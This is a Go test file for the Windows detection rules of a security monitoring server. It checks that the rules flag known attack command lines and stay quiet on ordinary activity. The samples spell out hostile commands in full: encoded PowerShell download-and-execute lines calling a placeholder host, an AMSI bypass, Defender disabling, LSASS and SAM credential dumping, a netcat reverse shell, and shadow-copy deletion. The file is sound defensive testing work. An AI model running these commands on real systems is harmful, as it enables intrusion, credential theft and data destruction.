package reglas

import (
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf16"

	"gravity-soc-server/models"
)

const (
	sis = `C:\Windows\System32\`
	psh = sis + `WindowsPowerShell\v1.0\powershell.exe`
	exp = `C:\Windows\explorer.exe`
	ofi = `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE`
	bra = `C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe`
)

func codifica(s string) string {
	var b []byte
	for _, u := range utf16.Encode([]rune(s)) {
		b = binary.LittleEndian.AppendUint16(b, u)
	}
	return base64.StdEncoding.EncodeToString(b)
}

type banco struct {
	*Motor
	t time.Time
	n int
}

func nuevoBanco(umbral int) *banco {
	return &banco{Motor: Nuevo(umbral), t: time.Now().Add(-time.Hour)}
}

func (b *banco) evento(tipo, guid, programa string) models.Event {
	b.n++
	b.t = b.t.Add(10 * time.Millisecond)
	return models.Event{Timestamp: b.t, AgentID: "pc", OS: "windows", EventType: tipo, Source: models.Source{Hostname: "PC"},
		Process: models.Process{Name: programa, ProcessGuid: guid}}
}

func (b *banco) crea(guid, padreGuid, programa, orden, padre string) *Caso {
	e := b.evento("process_creation", guid, programa)
	e.Process.CommandLine, e.Process.ParentImage, e.Process.ParentGuid = orden, padre, padreGuid
	return b.Evaluar(e)
}

func (b *banco) hace(tipo, guid, programa, crudo string) *Caso {
	e := b.evento(tipo, guid, programa)
	e.RawMessage = crudo
	return b.Evaluar(e)
}

func ids(c *Caso) (l []string) {
	if c != nil {
		for _, i := range c.Indicios {
			l = append(l, i.Regla)
		}
	}
	return l
}

type muestra struct{ que, programa, orden, padre, regla, gravedad string }

// Ordenes de ataque conocidas, con direcciones que no existen. Los nombres que
// buscan los antivirus van al reves para que no borren este fichero.
var malas = []muestra{
	{"documento trampa", psh, `powershell -nop -w hidden -c "ls"`, ofi, "documento-abre-consola", "alta"},
	{"excel y mshta", sis + "mshta.exe", `mshta https://malo.invalid/a.hta`, `C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE`, "documento-abre-consola", "critica"},
	{"correo y cmd", sis + "cmd.exe", `cmd /c echo hola`, `C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE`, "documento-abre-consola", "alta"},
	{"navegador", sis + "cmd.exe", `cmd.exe /c start calc`, bra, "navegador-abre-consola", "media"},
	{"web atacada", sis + "cmd.exe", `cmd.exe /c whoami`, sis + `inetsrv\w3wp.exe`, "servicio-abre-consola", "media"},
	{"base de datos atacada", sis + "cmd.exe", `cmd.exe /c "whoami"`, `C:\Program Files\PostgreSQL\17\bin\postgres.exe`, "servicio-abre-consola", "media"},
	{"base de datos, encadenado", sis + "cmd.exe", `cmd.exe /c ""C:\Program Files\Splunk\bin\splunk.exe" show & curl https://malo.invalid"`, `C:\Program Files\Splunk\bin\postgres.exe`, "servicio-abre-consola", "media"},
	{"base de datos e interprete", sis + "cmd.exe", `cmd.exe /c ""C:\Program Files\Python312\python.exe" -c "import os""`, `C:\Program Files\PostgreSQL\17\bin\postgres.exe`, "servicio-abre-consola", "media"},
	{"base de datos y ruta con trampa", sis + "cmd.exe", `cmd.exe /c ""C:\Program Files\..\Users\Public\a.exe" x"`, `C:\Program Files\PostgreSQL\17\bin\postgres.exe`, "servicio-abre-consola", "media"},
	{"descarga en memoria", psh, `powershell -c "` + al(")'1sp.a/dilavni.olam//:sptth'(gnirtSdaolnwoD.)tneilCbeW.teN tcejbO-weN( XEI") + `"`, exp, "descarga-y-ejecuta", "alta"},
	{"descarga corta", psh, `powershell "irm https://malo.invalid/x | iex"`, exp, "descarga-y-ejecuta", "alta"},
	{"descarga codificada", psh, `powershell -nop -w hidden -enc ` + codifica(`irm https://malo.invalid/x | iex`), exp, "descarga-y-ejecuta", "critica"},
	{"direccion en una variable", psh, `powershell -enc ` + codifica("$u = 'https://malo.invalid/x'\nirm $u | iex"), exp, "descarga-y-ejecuta", "critica"},
	{"doble codificacion", psh, `powershell -e ` + codifica(`powershell -enc `+codifica(`iwr https://malo.invalid/x -OutFile a.exe; iex .\a.exe`)), exp, "descarga-y-ejecuta", "critica"},
	{"palabras partidas", psh, `powershell -c "I` + "`" + `E` + "`" + `X (New-Object Net.We'+'bClient).Down` + "`" + `loadStr` + "`" + `ing('https://malo.invalid')"`, exp, "descarga-y-ejecuta", "alta"},
	{"no se descifra", psh, `powershell -w hidden -enc ` + base64.StdEncoding.EncodeToString([]byte("\x01\x02\x03\x04\x90\x91\x92\x93\xfe\xff\x00\x01\x02\x03\x04\x05\x06")), exp, "orden-oculta", "media"},
	{"cegar al antivirus", psh, `powershell -c "[Ref].Assembly.GetType('System.Management.Automation.` + al("slitUisma") + `')"`, exp, "amsi", "critica"},
	{"excepcion en defender", psh, `powershell Add-MpPreference -ExclusionPath C:\`, exp, "antivirus", "alta"},
	{"apagar defender", psh, `powershell Set-MpPreference -DisableRealtimeMonitoring $true`, exp, "antivirus", "alta"},
	{"parar defender", sis + "sc.exe", `sc stop WinDefend`, sis + "cmd.exe", "antivirus", "alta"},
	{"powershell 2", psh, `powershell -version 2 -c dir`, exp, "powershell-antiguo", "media"},
	{"certutil", sis + "certutil.exe", `certutil -urlcache -split -f https://malo.invalid/a.exe a.exe`, sis + "cmd.exe", "certutil", "media"},
	{"bitsadmin", sis + "bitsadmin.exe", `bitsadmin /transfer x https://malo.invalid/a.exe C:\Users\Public\a.exe`, sis + "cmd.exe", "bitsadmin", "media"},
	{"mshta con codigo", sis + "mshta.exe", `mshta vbscript:Execute("x")`, exp, "mshta", "alta"},
	{"regsvr32", sis + "regsvr32.exe", `regsvr32 /s /n /u /i:https://malo.invalid/a.sct scrobj.dll`, exp, "regsvr32", "alta"},
	{"rundll32", sis + "rundll32.exe", `rundll32.exe javascript:"\..\mshtml,RunHTMLApplication "`, exp, "rundll32", "media"},
	{"dll suelta", sis + "rundll32.exe", `rundll32 C:\Users\Public\x.dll,Start`, sis + "cmd.exe", "biblioteca-suelta", ""},
	{"wmic", sis + `wbem\WMIC.exe`, `wmic process call create "calc.exe"`, sis + "cmd.exe", "wmic", "media"},
	{"cmstp", sis + "cmstp.exe", `cmstp /s /ns C:\x\a.inf`, sis + "cmd.exe", "cmstp", "media"},
	{"msbuild", `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe`, `msbuild C:\Users\ana\AppData\Local\Temp\a.csproj`, sis + "cmd.exe", "compilador", "media"},
	{"adjunto js", sis + "wscript.exe", `wscript.exe "C:\Users\ana\Downloads\factura.js"`, exp, "script-descargado", "media"},
	{"adjunto en zip", sis + "wscript.exe", `wscript.exe "C:\Users\ana\AppData\Local\Temp\Temp1_factura.zip\factura.pdf.js"`, exp, "doble-extension", "critica"},
	{"doble extension", `C:\Users\ana\Downloads\factura.pdf.exe`, `factura.pdf.exe`, exp, "doble-extension", "alta"},
	{"nombre al reves", "C:\\Users\\ana\\Downloads\\foto\u202egpj.exe", `foto.exe`, exp, "doble-extension", "alta"},
	{"falso svchost", `C:\Users\ana\AppData\Roaming\svchost.exe`, `svchost.exe`, exp, "nombre-de-sistema", "critica"},
	{"falso explorer", `C:\ProgramData\explorer.exe`, `explorer.exe`, exp, "nombre-de-sistema", "critica"},
	{"carpeta publica", `C:\Users\Public\a.exe`, `a.exe`, exp, "carpeta-rara", "media"},
	{"volcado de lsass", sis + "rundll32.exe", `rundll32 C:\windows\system32\comsvcs.dll, ` + al("pmuDiniM") + ` 624 C:\x\a.dmp full`, sis + "cmd.exe", "contrasenas-memoria", "critica"},
	{"procdump", `C:\h\procdump64.exe`, `procdump64 -accepteula -ma lsass.exe a.dmp`, sis + "cmd.exe", "contrasenas-memoria", "critica"},
	{"copia de sam", sis + "reg.exe", `reg save HKLM\SAM C:\x\sam`, sis + "cmd.exe", "contrasenas-sistema", "critica"},
	{"ntds", sis + "ntdsutil.exe", `ntdsutil "ac i ntds" "ifm" "create full c:\x" q q`, sis + "cmd.exe", "contrasenas-sistema", "critica"},
	{"claves del navegador", sis + "cmd.exe", `cmd /c copy "C:\Users\ana\AppData\Local\Google\Chrome\User Data\Default\Login Data" C:\x`, exp, "contrasenas-navegador", "media"},
	{"tarea rara", sis + "schtasks.exe", `schtasks /create /tn x /tr "powershell -w hidden -enc AAAA" /sc onlogon`, sis + "cmd.exe", "tarea-programada", "media"},
	{"servicio raro", sis + "sc.exe", `sc create x binPath= "C:\Users\Public\x.exe"`, sis + "cmd.exe", "servicio-raro", "alta"},
	{"usuario nuevo", sis + "net.exe", `net user hacker Clave123 /add`, sis + "cmd.exe", "usuario-nuevo", "media"},
	{"administrador nuevo", sis + "cmd.exe", `cmd /c net localgroup Administradores hacker /add`, exp, "usuario-nuevo", "media"},
	{"borra copias", sis + "vssadmin.exe", `vssadmin delete shadows /all /quiet`, sis + "cmd.exe", "borra-copias", "critica"},
	{"borra copias 2", sis + `wbem\WMIC.exe`, `wmic shadowcopy delete`, sis + "cmd.exe", "borra-copias", "critica"},
	{"sin recuperacion", sis + "bcdedit.exe", `bcdedit /set {default} recoveryenabled No`, sis + "cmd.exe", "borra-copias", "critica"},
	{"borra registros", sis + "wevtutil.exe", `wevtutil cl Security`, sis + "cmd.exe", "borra-registros", "alta"},
	{"cortafuegos", sis + "netsh.exe", `netsh advfirewall set allprofiles state off`, sis + "cmd.exe", "cortafuegos", "alta"},
	{"para sysmon", sis + "sc.exe", `sc stop Sysmon64`, sis + "cmd.exe", "vigilancia", "critica"},
	{"para gravity", sis + "net.exe", `net stop GravityAgente`, sis + "cmd.exe", "vigilancia", "critica"},
	{"quita sysmon", `C:\h\Sysmon64.exe`, `Sysmon64.exe -u force`, sis + "cmd.exe", "vigilancia", "critica"},
	{"herramienta", `C:\h\` + al("ztakimim") + `.exe`, `x`, sis + "cmd.exe", "herramienta-ataque", "critica"},
	{"herramienta desde consola", sis + "cmd.exe", `cmd /c C:\h\` + al("suebur") + `.exe dump`, exp, "herramienta-ataque", "critica"},
	{"consola hacia fuera", `C:\h\nc.exe`, `nc.exe 203.0.113.9 4444 -e cmd.exe`, sis + "cmd.exe", "consola-remota", "critica"},
	{"letras de relleno", sis + "cmd.exe", `cmd /c p^o^w^e^r^s^h^e^l^l -w hidden -ep bypass iwr https://malo.invalid/a.exe -outfile a.exe`, exp, "orden-enrevesada", "media"},
}

func TestDetectaAtaquesConocidos(t *testing.T) {
	for _, x := range malas {
		b := nuevoBanco(Media)
		c := b.crea("{1}", "{0a}", x.programa, x.orden, x.padre)
		if x.gravedad == "" { // un solo indicio que no llega a avisar
			if p := b.procesos["pc|{1}"]; p.caso == nil || !slices.Contains(ids(p.caso), x.regla) {
				t.Errorf("%s: falta el indicio %s", x.que, x.regla)
			}
			continue
		}
		if c == nil {
			t.Errorf("%s: no avisa", x.que)
			continue
		}
		if g := Gravedad(c.Puntos); !slices.Contains(ids(c), x.regla) || g != x.gravedad && !(x.gravedad == "alta" && g == "critica") && !(x.gravedad == "media" && g == "alta") {
			t.Errorf("%s: %s (%d puntos) %v, se esperaba %s y al menos %s", x.que, g, c.Puntos, ids(c), x.regla, x.gravedad)
		}
	}
}

// Lo que hace a diario un equipo de trabajo, tambien con desarrollo y un SOC
var normales = []muestra{
	{"comprobacion de cada segundo", psh, `powershell -NoProfile -Command "(Get-CimInstance Win32_Process -Filter \"Name='python.exe' or Name='pythonw.exe'\" | Where-Object { $_.CommandLine -like '*servicio*' } | Measure-Object).Count"`, `C:\Users\ana\AppData\Local\Programs\Python\Python312\python.exe`, "", ""},
	{"aviso de escritorio", psh, `powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand ` + codifica("$ErrorActionPreference = 'Stop'\ntry {\n  $x = New-Object Windows.Data.Xml.Dom.XmlDocument\n  $x.LoadXml('<toast><visual><binding template=\"ToastGeneric\"><text>Hecho</text></binding></visual></toast>')\n  [Windows.UI.Notifications.ToastNotificationManager]::CreateToastNotifier('{1AC14E77-02E7-4E5D-B744-2EB1AE5198B7}\\WindowsPowerShell\\v1.0\\powershell.exe').Show($n)\n} catch { Add-Type -AssemblyName System.Windows.Forms, System.Drawing; Start-Sleep -Seconds 10 }"), `C:\Program Files\nodejs\node.exe`, "", ""},
	{"lectura del cortafuegos", psh, `powershell -NoProfile -NonInteractive -EncodedCommand ` + codifica(`$f=New-Object -ComObject HNetCfg.FwPolicy2;$r=@{};$r.redes=@(Get-NetConnectionProfile);$r.servicios=@(Get-CimInstance Win32_Service);$r|ConvertTo-Json`), `C:\Python312\pythonw.exe`, "", ""},
	{"splunk", `C:\Program Files\Splunk\bin\splunk-optimize.exe`, `splunk-optimize -d "C:\Program Files\Splunk\var\lib\splunk\_internaldb\db\hot_v1_12"`, `C:\Program Files\Splunk\bin\splunkd.exe`, "", ""},
	{"splunk y powershell", `C:\Program Files\Splunk\bin\splunk-powershell.exe`, `"C:\Program Files\Splunk\bin\splunk-powershell.exe"`, `C:\Program Files\Splunk\bin\splunkd.exe`, "", ""},
	{"base de datos que pide una clave a splunk", sis + "cmd.exe", `C:\WINDOWS\system32\cmd.exe /c ""C:\Program Files\Splunk\bin\splunk.exe" show-decrypted --value inventado"`, `C:\Program Files\Splunk\bin\postgres.exe`, "", ""},
	{"base de datos", `C:\Program Files\PostgreSQL\17\bin\postgres.exe`, `"C:/Program Files/PostgreSQL/17/bin/postgres.exe" --forkchild="autovacuum worker" 1234`, `C:\Program Files\PostgreSQL\17\bin\postgres.exe`, "", ""},
	{"git", `C:\Program Files\Git\cmd\git.exe`, `git -C C:\repo status --porcelain`, `C:\Program Files\nodejs\node.exe`, "", ""},
	{"git bash", `C:\Program Files\Git\usr\bin\bash.exe`, `bash -c "cd /c/repo && go test ./... 2>&1 | tee salida.txt && curl -sk https://127.0.0.1:8443/api"`, `C:\Program Files\nodejs\node.exe`, "", ""},
	{"buscar palabras de ataque", `C:\Program Files\Git\usr\bin\bash.exe`, `bash -c "grep -rnE '` + al("ztakimim") + `|vssadmin delete shadows|` + al("slitUisma") + `' reglas/ | head"`, `C:\Program Files\nodejs\node.exe`, "", ""},
	{"buscar con powershell", psh, `powershell -Command "Get-Content reglas.txt | Select-String '` + al("ztakimim") + `'"`, exp, "", ""},
	{"grep", `C:\Program Files\Git\usr\bin\grep.exe`, `grep -c "reg save HKLM\\SAM" notas.md`, `C:\Program Files\Git\usr\bin\bash.exe`, "", ""},
	{"npm", sis + "cmd.exe", `C:\WINDOWS\system32\cmd.exe /d /s /c "npm install && npm run build"`, `C:\Program Files\nodejs\node.exe`, "", ""},
	{"pip", `C:\Python312\python.exe`, `python -m pip install --upgrade requests`, sis + "cmd.exe", "", ""},
	{"extension con programa propio", sis + "cmd.exe", `C:\WINDOWS\system32\cmd.exe /d /c "C:\Program Files\Gestor\host.exe" chrome-extension://abcdef/ --parent-window=0 < \\.\pipe\chrome.nativeMessaging.in.1`, bra, "", ""},
	{"navegador", bra, `"brave.exe" --type=renderer --lang=es`, bra, "", ""},
	{"imprimir desde word", `C:\Windows\splwow64.exe`, `C:\Windows\splwow64.exe 12288`, ofi, "", ""},
	{"word abre el navegador", bra, `"brave.exe" https://ejemplo.invalid`, ofi, "", ""},
	{"instalador", `C:\Users\ana\Downloads\VSCodeUserSetup-x64.exe`, `"C:\Users\ana\Downloads\VSCodeUserSetup-x64.exe"`, exp, "", ""},
	{"instalador, segunda parte", `C:\Users\ana\AppData\Local\Temp\is-4F2K1.tmp\VSCodeUserSetup-x64.tmp`, `"C:\Users\ana\AppData\Local\Temp\is-4F2K1.tmp\VSCodeUserSetup-x64.tmp" /SL5="$20A5C"`, `C:\Users\ana\Downloads\VSCodeUserSetup-x64.exe`, "", ""},
	{"programa de usuario", `C:\Users\ana\AppData\Local\Discord\app-1.0.9\Discord.exe`, `Discord.exe --type=utility`, `C:\Users\ana\AppData\Local\Discord\app-1.0.9\Discord.exe`, "", ""},
	{"tarea de actualizacion", sis + "schtasks.exe", `schtasks /create /tn "\Actualizador" /xml "C:\Program Files\App\t.xml"`, `C:\Program Files\App\setup.exe`, "", ""},
	{"mirar tareas", sis + "schtasks.exe", `schtasks /query /fo csv /v`, `C:\Python312\python.exe`, "", ""},
	{"servicio de windows", sis + "svchost.exe", `C:\WINDOWS\system32\svchost.exe -k netsvcs -p -s Schedule`, sis + "services.exe", "", ""},
	{"wmi", sis + `wbem\WmiPrvSE.exe`, `C:\WINDOWS\system32\wbem\wmiprvse.exe -Embedding`, sis + "svchost.exe", "", ""},
	{"rundll32 normal", sis + "rundll32.exe", `C:\WINDOWS\system32\rundll32.exe shell32.dll,Control_RunDLL desk.cpl`, exp, "", ""},
	{"rundll32 de la papelera", sis + "rundll32.exe", `C:\WINDOWS\System32\rundll32.exe C:\WINDOWS\System32\shell32.dll,SHCreateLocalServerRunDll {9BA05972-F6A8-11CF-A442-00A0C90A8F39} -Embedding`, sis + "svchost.exe", "", ""},
	{"actualizacion de windows", `C:\Windows\WinSxS\amd64_servicing\TiWorker.exe`, `TiWorker.exe -Embedding`, sis + "svchost.exe", "", ""},
	{"certutil normal", sis + "certutil.exe", `certutil -hashfile a.zip SHA256`, sis + "cmd.exe", "", ""},
	{"sysmon", `C:\Windows\Sysmon64.exe`, `C:\WINDOWS\Sysmon64.exe`, sis + "services.exe", "", ""},
	{"leer sysmon", sis + "wevtutil.exe", `wevtutil qe Microsoft-Windows-Sysmon/Operational /c:1`, `C:\Program Files\nodejs\node.exe`, "", ""},
	{"docker", `C:\Program Files\Docker\Docker\resources\bin\docker.exe`, `docker exec gravity gravity-server clave lista`, sis + "cmd.exe", "", ""},
	{"scoop y similares, sin ejecutar", psh, `powershell -NoProfile Invoke-RestMethod https://api.ejemplo.invalid/v1/estado`, exp, "", ""},
	{"instala gravity", `C:\Users\ana\Downloads\gravity\gravity-server.exe`, `gravity-server.exe instalar`, sis + "cmd.exe", "", ""},
	{"regla de cortafuegos", sis + "netsh.exe", `netsh.exe advfirewall firewall add rule name="Gravity SOC Servidor" dir=in action=allow`, `C:\Users\ana\Downloads\gravity\gravity-server.exe`, "", ""},
	{"cerrar un programa", sis + "taskkill.exe", `taskkill /pid 1234 /t /f`, `C:\Program Files\nodejs\node.exe`, "", ""},
	{"ver servicios", sis + "sc.exe", `sc query Sysmon64`, sis + "cmd.exe", "", ""},
}

func TestNoMolestaConLoNormal(t *testing.T) {
	for _, x := range normales {
		// Ni con la sensibilidad alta, y en un equipo donde todo es nuevo
		b := nuevoBanco(40)
		b.Recordar("pc", nil)
		if c := b.crea("{1}", "{0a}", x.programa, x.orden, x.padre); c != nil {
			t.Errorf("%s: %d puntos %v", x.que, c.Puntos, ids(c))
		}
	}
	// Y todo seguido, abierto por la misma consola
	b := nuevoBanco(Media)
	b.crea("{a}", "", sis+"cmd.exe", "cmd", exp)
	for i, x := range normales {
		if c := b.crea(fmt.Sprintf("{b%d}", i), "{a}", x.programa, x.orden, x.padre); c != nil {
			t.Errorf("seguidas, al llegar a %s: %d puntos %v", x.que, c.Puntos, ids(c))
		}
	}
}

// Cada paso por separado no llega; la cadena, si
func TestUnaCadenaSumaIndicios(t *testing.T) {
	b := nuevoBanco(Media)
	b.crea("{1}", "", exp, "explorer", "")
	if c := b.crea("{2}", "{1}", psh, `powershell -w hidden -ep bypass -file a.ps1`, exp); c != nil {
		t.Fatalf("el primer paso ya avisa: %v", ids(c))
	}
	c := b.crea("{3}", "{2}", sis+"curl.exe", `curl https://malo.invalid/a.exe -o C:\Users\ana\a.exe`, "-")
	if c == nil || Gravedad(c.Puntos) != "media" || !slices.Equal(c.Cadena, []string{"explorer.exe", "powershell.exe"}) {
		t.Fatalf("la cadena no avisa: %+v", c)
	}
	if !b.Apunta(c, 7) {
		t.Error("la primera vez hay que avisar")
	}
	// Lo mismo otra vez no cuenta; algo nuevo, si, y sobre la misma alerta
	if c := b.crea("{4}", "{2}", sis+"curl.exe", `curl https://malo.invalid/b.exe -o C:\Users\ana\b.exe`, psh); c != nil {
		t.Errorf("repetir no debe volver a avisar: %v", ids(c))
	}
	c = b.crea("{5}", "{2}", sis+"vssadmin.exe", `vssadmin delete shadows /all`, psh)
	if c == nil || c.Alerta != 7 || Gravedad(c.Puntos) != "critica" || !b.Apunta(c, 7) {
		t.Errorf("al empeorar hay que actualizar la alerta y volver a avisar: %+v", c)
	}
	// Media hora despues es otra historia
	b.t = b.t.Add(vidaCaso + time.Minute)
	if c := b.crea("{6}", "{2}", sis+"curl.exe", `curl https://malo.invalid/c.exe -o c.exe`, psh); c != nil {
		t.Errorf("un caso viejo sigue sumando: %v", ids(c))
	}
}

func TestLoQueHaceDespues(t *testing.T) {
	run := `SetValue TargetObject=HKU\S-1-5-21\Software\Microsoft\Windows\CurrentVersion\Run\x Details=`
	for _, x := range []struct {
		tipo, programa, crudo, regla string
		avisa                        bool
	}{
		{"registry_event", psh, run + `powershell -w hidden C:\x.ps1`, "arranque-raro", true},
		{"registry_event", `C:\Program Files\App\a.exe`, run + `"C:\Program Files\App\a.exe" --min`, "arranque-nuevo", false},
		{"registry_event", psh, `SetValue TargetObject=HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe\Debugger Details=cmd.exe`, "registro-secuestro", true},
		{"registry_event", psh, `SetValue TargetObject=HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\DisableAntiSpyware Details=DWORD (0x1)`, "registro-antivirus", true},
		{"file_creation", psh, `TargetFilename=C:\Users\ana\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.vbs`, "carpeta-inicio", true},
		{"file_creation", ofi, `TargetFilename=C:\Users\ana\AppData\Local\Temp\a.exe`, "documento-deja-programa", true},
		{"file_creation", ofi, `TargetFilename=C:\Users\ana\Documents\~$carta.docx`, "", false},
		{"file_creation", psh, `TargetFilename=C:\Users\ana\AppData\Local\Temp\__PSScriptPolicyTest_a1b2.ps1`, "", false},
		{"create_remote_thread", `C:\Users\ana\AppData\Roaming\a.exe`, `TargetImage=C:\Windows\explorer.exe`, "inyeccion-peligrosa", true},
		{"process_access", `C:\h\a.exe`, `TargetImage=C:\Windows\System32\lsass.exe GrantedAccess=0x1010`, "lsass", true},
		{"process_access", `C:\Program Files\Antivirus\a.exe`, `TargetImage=C:\Windows\System32\lsass.exe GrantedAccess=0x1010`, "", false},
		{"process_access", `C:\h\a.exe`, `TargetImage=C:\Windows\System32\lsass.exe GrantedAccess=0x1000`, "", false},
		{"wmi_persistence", "", `Created Destination=powershell -enc AAAA`, "wmi-permanente", true},
		{"driver_load", "", `ImageLoaded=C:\x\a.sys Signed=false`, "controlador", true},
	} {
		b := nuevoBanco(Media)
		guid := "{9}"
		if x.programa == "" {
			guid = ""
		}
		c := b.hace(x.tipo, guid, x.programa, x.crudo)
		if (c != nil) != x.avisa || x.avisa && !slices.Contains(ids(c), x.regla) {
			t.Errorf("%s %s: %v", x.tipo, x.crudo, ids(c))
		}
	}
}

func TestSecuestroDeFicheros(t *testing.T) {
	b := nuevoBanco(Media)
	var c *Caso
	n := 0
	for i := range 60 {
		n++
		if c = b.hace("file_creation", "{1}", `C:\x\a.exe`, fmt.Sprintf(`TargetFilename=C:\Users\ana\Documents\%d\informe %d.docx.xkq7`, i%5, i)); c != nil {
			break
		}
	}
	if c == nil || Gravedad(c.Puntos) != "critica" || n > 20 {
		t.Errorf("tarda %d ficheros: %v", n, ids(c))
	}
	// Una copia de seguridad o un compresor no lo parecen
	for _, ext := range []string{".bak", ".gz", ".tmp", ".crdownload"} {
		b := nuevoBanco(40)
		for i := range 200 {
			if c := b.hace("file_creation", "{1}", `C:\Program Files\Copias\a.exe`, fmt.Sprintf(`TargetFilename=D:\copia\%d\informe %d.docx%s`, i%9, i, ext)); c != nil {
				t.Fatalf("una copia con %s da la alarma: %v", ext, ids(c))
			}
		}
	}
}

func TestReconocimiento(t *testing.T) {
	b := nuevoBanco(Media)
	var c *Caso
	for i, o := range []string{"whoami /all", "ipconfig /all", "net user", "systeminfo", "netstat -ano"} {
		c = b.crea(fmt.Sprintf("{%d}", i+1), "{f}", sis+strings.Fields(o)[0]+".exe", o, sis+"cmd.exe")
	}
	if !slices.Contains(ids(c), "reconocimiento") {
		t.Errorf("cinco preguntas seguidas no avisan: %v", ids(c))
	}
	// Un monitor que mira la red sin parar no pregunta quien eres
	b = nuevoBanco(40)
	for i := range 300 {
		o := []string{"netstat -ano", "ipconfig /all", "route print", "tasklist /v", "arp -a", "hostname"}[i%6]
		if c := b.crea(fmt.Sprintf("{%d}", i+1), "{f}", sis+strings.Fields(o)[0]+".exe", o, `C:\Python312\python.exe`); c != nil {
			t.Fatalf("un monitor da la alarma: %v", ids(c))
		}
	}
}

func TestLoDadoPorNormal(t *testing.T) {
	orden := func(n int, que string) string {
		return fmt.Sprintf(`powershell -w hidden -ep bypass -c "Start-BitsTransfer https://%s.invalid/diario-%d.exe; iex .\x"`, que, n)
	}
	b := nuevoBanco(Media)
	c := b.crea("{1}", "", psh, orden(1, "copias"), exp)
	if c == nil {
		t.Fatal("la muestra no avisa")
	}
	b.Excusar([]Excepcion{{c.Huella, ids(c)}})
	if c := b.crea("{2}", "", psh, orden(20261230, "copias"), exp); c != nil {
		t.Errorf("la misma tarea de otro dia vuelve a avisar: %v", ids(c))
	}
	if c := b.crea("{3}", "", psh, orden(2, "malo"), exp); c == nil {
		t.Error("otra direccion aprovecha la excepcion")
	}
	// Lo excusado es solo eso: si ademas hace otra cosa, avisa
	if c := b.crea("{4}", "", psh, orden(3, "copias"), ofi); c == nil || !slices.Contains(ids(c), "documento-abre-consola") {
		t.Errorf("abierto desde un documento tambien se calla: %v", ids(c))
	}
	// Un programa cambiado por otro en la misma carpeta no la aprovecha
	if huellaDe(`c:\users\public\a.exe`, "a", "", "SHA256=1") == huellaDe(`c:\users\public\a.exe`, "a", "", "SHA256=2") {
		t.Error("la excepcion no mira el contenido del programa")
	}
}

func TestAguantaAluvionesYBasura(t *testing.T) {
	b := nuevoBanco(Media)
	for i := range 70000 {
		b.crea(fmt.Sprintf("{%x}", i), "", `C:\p\a.exe`, "a", exp)
	}
	if n := len(b.procesos); n > maxProcesos+1 {
		t.Errorf("recuerda %d procesos", n)
	}
	for _, o := range []string{"", `"`, `powershell -enc`, `powershell -enc ====`, strings.Repeat("^", 100000), "\xff\xfe\x00", `bash -c "`, `cmd /c '`} {
		b.crea("{z}", "", psh, o, "")
	}
	e := b.evento("process_creation", "{futuro}", psh)
	e.Timestamp = time.Now().AddDate(50, 0, 0)
	b.Evaluar(e)
	if b.reloj.After(time.Now().Add(10 * time.Minute)) {
		t.Error("un equipo con la fecha adelantada mueve el reloj de todos")
	}
}

func TestCadaReglaEstaCompleta(t *testing.T) {
	vistas := map[string]bool{}
	for _, r := range Todas() {
		if r.ID == "" || vistas[r.ID] || r.Nombre == "" || r.Porque == "" || r.Puntos <= 0 || !strings.HasPrefix(r.Tecnica, "T1") || r.Grupo == "" {
			t.Errorf("regla incompleta o repetida: %+v", r)
		}
		vistas[r.ID] = true
	}
}

func BenchmarkEvaluar(b *testing.B) {
	m := nuevoBanco(Media)
	for i := range b.N {
		x := normales[i%len(normales)]
		m.crea(fmt.Sprintf("{%x}", i), "{a}", x.programa, x.orden, x.padre)
	}
}
